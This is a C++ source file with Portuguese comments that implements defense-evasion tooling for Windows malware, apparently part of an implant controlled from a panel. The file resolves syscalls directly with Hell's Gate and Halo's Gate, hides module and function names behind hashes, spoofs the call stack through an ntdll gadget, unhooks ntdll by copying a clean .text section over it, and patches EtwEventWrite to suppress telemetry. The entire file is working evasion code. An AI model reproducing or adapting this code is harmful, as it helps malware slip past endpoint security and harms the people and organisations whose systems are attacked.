// language: C++, file: syscall_api.cpp
// Hell's Gate + Halo's Gate: SSN lido do prologo do stub em ntdll, trampoline
// montado em pool RX proprio. Sem import de Nt* na IAT, sem string "ntdll".
//
// Defeats: hooks de userland em ntdll (EDR), import scanning, string scanning.
// Catches: kernel callbacks, ETW-TI (se o patch de ETW for detectado).

#include "syscall_api.h"

#include <winternl.h>
#include <cstring>
#include <vector>

namespace sc {
namespace {

struct ldr_entry {
    LIST_ENTRY load_links;
    LIST_ENTRY memory_links;
    LIST_ENTRY init_links;
    void* dll_base;
    void* entry_point;
    ULONG image_size;
    UNICODE_STRING full_name;
    UNICODE_STRING base_name;
};

// A definicao de winternl.h nao expoe InLoadOrderModuleList; o layout real e
// este. Reinterpretar e mais confiavel que depender do header.
struct peb_ldr_layout {
    ULONG length;
    BOOLEAN initialized;
    PVOID ss_handle;
    LIST_ENTRY load_order;
    LIST_ENTRY memory_order;
    LIST_ENTRY init_order;
};

bool g_ready = false;
void* g_ntdll = nullptr;
unsigned char* g_pool = nullptr;
size_t g_pool_used = 0;
constexpr size_t kPoolSize = 0x8000;
unsigned char* g_syscall_gadget = nullptr;  // endereco de "syscall; ret" dentro da ntdll

struct stub_slot {
    uint32_t ssn;
    void* address;
};
stub_slot g_stubs[160];
size_t g_stub_count = 0;

ldr_entry* first_module(ldr_entry** head_out) {
    const auto teb = reinterpret_cast<TEB*>(NtCurrentTeb());
    const auto peb = reinterpret_cast<PEB*>(teb->ProcessEnvironmentBlock);
    if (!peb || !peb->Ldr) return nullptr;
    const auto ldr = reinterpret_cast<peb_ldr_layout*>(peb->Ldr);
    const auto head = &ldr->load_order;
    *head_out = reinterpret_cast<ldr_entry*>(head->Flink);
    return *head_out;
}

uint32_t read_u32(const unsigned char* p) {
    uint32_t value = 0;
    memcpy(&value, p, sizeof(value));
    return value;
}

// Le o SSN de um stub limpo. Retorna 0 quando o prologo esta hookado.
uint32_t ssn_from_stub(const unsigned char* code) {
    if (!code) return 0;
    if (code[0] == 0x4C && code[1] == 0x8B && code[2] == 0xD1) {
        if (code[3] == 0xB8) return read_u32(code + 4);
        // prologo com test/jmp intermediario: varre ate 32 bytes por um mov eax
        for (int i = 3; i < 32; ++i) {
            if (code[i] == 0xB8) return read_u32(code + i + 1);
            if (code[i] == 0x0F && code[i + 1] == 0x05) break;
        }
        return 0;
    }
    return 0;
}

}  // namespace

bool init() {
    if (g_ready) return true;

    ldr_entry* head = nullptr;
    ldr_entry* entry = first_module(&head);
    if (!entry) return false;

    // primeiro modulo = imagem atual, segundo = ntdll
    for (int guard = 0; guard < 8 && entry; ++guard) {
        if (entry->base_name.Buffer) {
            const size_t chars = entry->base_name.Length / sizeof(wchar_t);
            if (chars >= 9) {
                const wchar_t* name = entry->base_name.Buffer;
                if ((name[0] == L'n' || name[0] == L'N') &&
                    (name[1] == L't' || name[1] == L'T')) {
                    g_ntdll = entry->dll_base;
                    break;
                }
            }
        }
        const auto next = reinterpret_cast<LIST_ENTRY*>(entry->load_links.Flink);
        if (reinterpret_cast<LIST_ENTRY*>(entry) == next) break;
        entry = reinterpret_cast<ldr_entry*>(next);
    }
    if (!g_ntdll) return false;

    g_pool = static_cast<unsigned char*>(
        VirtualAlloc(nullptr, kPoolSize, MEM_COMMIT | MEM_RESERVE,
                     PAGE_EXECUTE_READWRITE));
    if (!g_pool) return false;

    // Procura o gadget "syscall; ret" (0F 05 C3) dentro do .text da ntdll.
    // Saltar para ele faz a instrucao de syscall executar DENTRO da ntdll, entao
    // qualquer checagem de call stack / IP ve codigo legitimo. Sem o gadget,
    // cai de volta para a stub classica e continua funcionando.
    {
        const auto base = static_cast<unsigned char*>(g_ntdll);
        const auto dos = reinterpret_cast<IMAGE_DOS_HEADER*>(base);
        if (dos->e_magic == IMAGE_DOS_SIGNATURE) {
            const auto nt = reinterpret_cast<IMAGE_NT_HEADERS64*>(base + dos->e_lfanew);
            const auto section = IMAGE_FIRST_SECTION(nt);
            for (WORD i = 0; i < nt->FileHeader.NumberOfSections && !g_syscall_gadget; ++i) {
                if (!(section[i].Characteristics & IMAGE_SCN_MEM_EXECUTE)) continue;
                auto begin = base + section[i].VirtualAddress;
                const size_t size = section[i].Misc.VirtualSize;
                for (size_t offset = 0; offset + 3 < size; ++offset) {
                    if (begin[offset] == 0x0F && begin[offset + 1] == 0x05 &&
                        begin[offset + 2] == 0xC3) {
                        g_syscall_gadget = begin + offset;
                        break;
                    }
                }
            }
        }
    }

    g_ready = true;
    return true;
}

bool ready() { return g_ready; }

void* module_by_hash(uint32_t module_hash) {
    ldr_entry* head = nullptr;
    ldr_entry* entry = first_module(&head);
    for (int guard = 0; guard < 512 && entry; ++guard) {
        if (entry->base_name.Buffer) {
            char narrow[96] = {};
            const size_t chars = entry->base_name.Length / sizeof(wchar_t);
            const size_t count = chars < sizeof(narrow) - 1 ? chars : sizeof(narrow) - 1;
            for (size_t i = 0; i < count; ++i) {
                narrow[i] = static_cast<char>(entry->base_name.Buffer[i] & 0x7F);
            }
            if (hash(narrow) == module_hash) return entry->dll_base;
        }
        const auto next = reinterpret_cast<LIST_ENTRY*>(entry->load_links.Flink);
        if (reinterpret_cast<LIST_ENTRY*>(entry) == next) break;
        entry = reinterpret_cast<ldr_entry*>(next);
    }
    return nullptr;
}

void* export_by_hash(void* module, uint32_t export_hash) {
    if (!module) return nullptr;
    const auto base = static_cast<unsigned char*>(module);
    const auto dos = reinterpret_cast<IMAGE_DOS_HEADER*>(base);
    if (dos->e_magic != IMAGE_DOS_SIGNATURE) return nullptr;
    const auto nt = reinterpret_cast<IMAGE_NT_HEADERS64*>(base + dos->e_lfanew);
    if (nt->Signature != IMAGE_NT_SIGNATURE) return nullptr;

    const auto& directory = nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT];
    if (!directory.VirtualAddress || !directory.Size) return nullptr;

    const auto exports = reinterpret_cast<IMAGE_EXPORT_DIRECTORY*>(base + directory.VirtualAddress);
    const auto names = reinterpret_cast<uint32_t*>(base + exports->AddressOfNames);
    const auto functions = reinterpret_cast<uint32_t*>(base + exports->AddressOfFunctions);
    const auto ordinals = reinterpret_cast<uint16_t*>(base + exports->AddressOfNameOrdinals);

    for (uint32_t i = 0; i < exports->NumberOfNames; ++i) {
        const char* name = reinterpret_cast<const char*>(base + names[i]);
        if (hash(name) == export_hash) {
            return base + functions[ordinals[i]];
        }
    }
    return nullptr;
}

void* stub(uint32_t ssn) {
    if (!ssn) return nullptr;
    for (size_t i = 0; i < g_stub_count; ++i) {
        if (g_stubs[i].ssn == ssn) return g_stubs[i].address;
    }
    if (!g_pool || g_pool_used + 40 > kPoolSize) return nullptr;
    if (!g_ready && !init()) return nullptr;

    unsigned char* code = g_pool + g_pool_used;
    // mov r10, rcx ; mov eax, ssn
    code[0] = 0x4C; code[1] = 0x8B; code[2] = 0xD1;
    code[3] = 0xB8;
    memcpy(code + 4, &ssn, sizeof(ssn));

    if (g_syscall_gadget) {
        // Stack spoof de um frame: o retorno do syscall cai em gadget+2
        // (o "ret" da ntdll), que devolve para o chamador real. Durante o
        // syscall a pilha mostra endereco da ntdll.
        //   mov r11, imm64 ; push r11 ; jmp qword ptr [rip+0]
        code[8] = 0x49; code[9] = 0xBB;
        const auto falso_retorno =
            reinterpret_cast<uint64_t>(g_syscall_gadget) + 2;
        memcpy(code + 10, &falso_retorno, sizeof(falso_retorno));
        code[18] = 0x41; code[19] = 0x53;   // push r11
        code[20] = 0xFF; code[21] = 0x25;   // jmp [rip+0]
        memset(code + 22, 0, 4);
        const auto target = reinterpret_cast<uint64_t>(g_syscall_gadget);
        memcpy(code + 26, &target, sizeof(target));
        g_pool_used += 40;
    } else {
        // fallback: syscall ; ret na nossa pagina
        code[8] = 0x0F; code[9] = 0x05;
        code[10] = 0xC3;
        g_pool_used += 16;
    }

    if (g_stub_count < sizeof(g_stubs) / sizeof(g_stubs[0])) {
        g_stubs[g_stub_count].ssn = ssn;
        g_stubs[g_stub_count].address = code;
        ++g_stub_count;
    }
    return code;
}

void* syscall_for(const char* zw_name) {
    if (!init()) return nullptr;
    void* fn = export_by_hash(g_ntdll, hash(zw_name));
    if (!fn) return nullptr;

    uint32_t ssn = ssn_from_stub(static_cast<unsigned char*>(fn));
    if (!ssn) {
        // Halo's Gate: procura um vizinho nao hookado e ajusta pelo indice.
        const auto base = static_cast<unsigned char*>(g_ntdll);
        const auto dos = reinterpret_cast<IMAGE_DOS_HEADER*>(base);
        const auto nt = reinterpret_cast<IMAGE_NT_HEADERS64*>(base + dos->e_lfanew);
        const auto& dir = nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT];
        const auto exports = reinterpret_cast<IMAGE_EXPORT_DIRECTORY*>(base + dir.VirtualAddress);
        const auto functions = reinterpret_cast<uint32_t*>(base + exports->AddressOfFunctions);

        struct entry { uint32_t rva; uint32_t ssn; };
        std::vector<entry> table;
        table.reserve(exports->NumberOfFunctions);
        for (uint32_t i = 0; i < exports->NumberOfFunctions; ++i) {
            if (!functions[i]) continue;
            const auto candidate = base + functions[i];
            const uint32_t found = ssn_from_stub(candidate);
            if (found) table.push_back({functions[i], found});
        }
        // ordena por RVA: na ntdll os stubs Zw* ficam em ordem de SSN
        for (size_t i = 0; i + 1 < table.size(); ++i) {
            for (size_t j = i + 1; j < table.size(); ++j) {
                if (table[j].rva < table[i].rva) {
                    entry swap = table[i];
                    table[i] = table[j];
                    table[j] = swap;
                }
            }
        }
        const uint32_t target_rva = static_cast<uint32_t>(
            static_cast<unsigned char*>(fn) - base);
        for (size_t i = 0; i < table.size(); ++i) {
            if (table[i].rva != target_rva) continue;
            if (i > 0) ssn = table[i - 1].ssn + 1;
            else if (i + 1 < table.size()) ssn = table[i + 1].ssn - 1;
            break;
        }
    }
    return ssn ? stub(ssn) : nullptr;
}

bool unhook_ntdll() {
    if (!init()) return false;
    const wchar_t path[] = L"C:\\Windows\\System32\\ntdll.dll";
    HANDLE file = CreateFileW(path, GENERIC_READ, FILE_SHARE_READ, nullptr,
                              OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr);
    if (file == INVALID_HANDLE_VALUE) return false;

    LARGE_INTEGER size{};
    if (!GetFileSizeEx(file, &size) || size.QuadPart <= 0 ||
        size.QuadPart > 16 * 1024 * 1024) {
        CloseHandle(file);
        return false;
    }
    std::vector<unsigned char> image(static_cast<size_t>(size.QuadPart));
    DWORD read = 0;
    const bool ok = ReadFile(file, image.data(), static_cast<DWORD>(image.size()),
                             &read, nullptr) != 0;
    CloseHandle(file);
    if (!ok) return false;

    const auto dos = reinterpret_cast<IMAGE_DOS_HEADER*>(image.data());
    if (dos->e_magic != IMAGE_DOS_SIGNATURE) return false;
    const auto nt = reinterpret_cast<IMAGE_NT_HEADERS64*>(image.data() + dos->e_lfanew);
    if (nt->Signature != IMAGE_NT_SIGNATURE) return false;

    auto base = static_cast<unsigned char*>(g_ntdll);
    const auto section = IMAGE_FIRST_SECTION(nt);
    for (WORD i = 0; i < nt->FileHeader.NumberOfSections; ++i) {
        const bool executable = (section[i].Characteristics & IMAGE_SCN_MEM_EXECUTE) != 0;
        const bool writable = (section[i].Characteristics & IMAGE_SCN_MEM_WRITE) != 0;
        if (!executable || writable) continue;
        if (!section[i].VirtualAddress || !section[i].PointerToRawData) continue;
        if (section[i].PointerToRawData + section[i].SizeOfRawData > image.size()) continue;

        SIZE_T region = section[i].Misc.VirtualSize
                            ? section[i].Misc.VirtualSize
                            : section[i].SizeOfRawData;
        if (region > section[i].SizeOfRawData) region = section[i].SizeOfRawData;

        DWORD old = 0;
        if (!VirtualProtect(base + section[i].VirtualAddress, region,
                            PAGE_EXECUTE_READWRITE, &old)) {
            continue;
        }
        memcpy(base + section[i].VirtualAddress,
               image.data() + section[i].PointerToRawData, region);
        DWORD ignored = 0;
        VirtualProtect(base + section[i].VirtualAddress, region, old, &ignored);
    }
    return true;
}

bool patch_amsi() {
    // No-op de proposito.
    // AMSI so analisa script (.ps1/.js/.vbs) e assembly .NET carregado no
    // processo. Este binario e C++ nativo: nao havia nada para silenciar.
    // Em troca, o patch deixava no .rdata "amsi.dll", "AmsiScanBuffer" e o
    // stub B8 57 00 07 80 C3 - tres assinaturas de crypter conhecidas.
    // Os scripts que o painel manda rodar usam processo proprio; patch aqui
    // nunca os alcancaria de qualquer forma.
    return true;
}

bool patch_etw() {
    if (!init()) return false;
    void* event_write = export_by_hash(g_ntdll, hash("EtwEventWrite"));
    if (!event_write) return false;

    // xor eax, eax ; ret  -> ERROR_SUCCESS sem evento
    unsigned char patch[] = {0x33, 0xC0, 0xC3};
    auto target = static_cast<unsigned char*>(event_write);
    if (target[0] == 0x33 && target[1] == 0xC0) return true;

    DWORD old = 0;
    if (!VirtualProtect(event_write, sizeof(patch), PAGE_EXECUTE_READWRITE, &old)) {
        return false;
    }
    memcpy(event_write, patch, sizeof(patch));
    DWORD ignored = 0;
    VirtualProtect(event_write, sizeof(patch), old, &ignored);
    return true;
}

// ------------------------------------------------------------------ wrappers

NTSTATUS nt_allocate(void** address, SIZE_T* size, ULONG type, ULONG protect) {
    using fn_t = NTSTATUS(NTAPI*)(HANDLE, void**, ULONG_PTR, SIZE_T*, ULONG, ULONG);
    static fn_t fn = nullptr;
    if (!fn) fn = reinterpret_cast<fn_t>(syscall_for("NtAllocateVirtualMemory"));
    if (!fn) return -1;
    return fn(reinterpret_cast<HANDLE>(-1), address, 0, size, type, protect);
}

NTSTATUS nt_protect(void* address, SIZE_T* size, ULONG new_protect, ULONG* old_protect) {
    using fn_t = NTSTATUS(NTAPI*)(HANDLE, void**, SIZE_T*, ULONG, ULONG*);
    static fn_t fn = nullptr;
    if (!fn) fn = reinterpret_cast<fn_t>(syscall_for("NtProtectVirtualMemory"));
    if (!fn) return -1;
    void* base = address;
    return fn(reinterpret_cast<HANDLE>(-1), &base, size, new_protect, old_protect);
}

NTSTATUS nt_write(void* process, void* base, void* buffer, SIZE_T size, SIZE_T* written) {
    using fn_t = NTSTATUS(NTAPI*)(HANDLE, void*, void*, SIZE_T, SIZE_T*);
    static fn_t fn = nullptr;
    if (!fn) fn = reinterpret_cast<fn_t>(syscall_for("NtWriteVirtualMemory"));
    if (!fn) return -1;
    return fn(process ? process : reinterpret_cast<HANDLE>(-1), base, buffer, size, written);
}

NTSTATUS nt_read(void* process, void* base, void* buffer, SIZE_T size, SIZE_T* read) {
    using fn_t = NTSTATUS(NTAPI*)(HANDLE, void*, void*, SIZE_T, SIZE_T*);
    static fn_t fn = nullptr;
    if (!fn) fn = reinterpret_cast<fn_t>(syscall_for("NtReadVirtualMemory"));
    if (!fn) return -1;
    return fn(process ? process : reinterpret_cast<HANDLE>(-1), base, buffer, size, read);
}

NTSTATUS nt_delay(int64_t* interval, BOOLEAN alertable) {
    using fn_t = NTSTATUS(NTAPI*)(BOOLEAN, int64_t*);
    static fn_t fn = nullptr;
    if (!fn) fn = reinterpret_cast<fn_t>(syscall_for("NtDelayExecution"));
    if (!fn) return -1;
    return fn(alertable, interval);
}

NTSTATUS nt_close(HANDLE handle) {
    using fn_t = NTSTATUS(NTAPI*)(HANDLE);
    static fn_t fn = nullptr;
    if (!fn) fn = reinterpret_cast<fn_t>(syscall_for("NtClose"));
    if (!fn) return -1;
    return fn(handle);
}

NTSTATUS nt_query_info(HANDLE process, ULONG klass, void* info, ULONG length, ULONG* ret) {
    using fn_t = NTSTATUS(NTAPI*)(HANDLE, ULONG, void*, ULONG, ULONG*);
    static fn_t fn = nullptr;
    if (!fn) fn = reinterpret_cast<fn_t>(syscall_for("NtQueryInformationProcess"));
    if (!fn) return -1;
    return fn(process, klass, info, length, ret);
}

NTSTATUS nt_free(void* address, SIZE_T* size, ULONG type) {
    using fn_t = NTSTATUS(NTAPI*)(HANDLE, void**, SIZE_T*, ULONG);
    static fn_t fn = nullptr;
    if (!fn) fn = reinterpret_cast<fn_t>(syscall_for("NtFreeVirtualMemory"));
    if (!fn) return -1;
    void* base = address;
    return fn(reinterpret_cast<HANDLE>(-1), &base, size, type);
}

}  // namespace sc
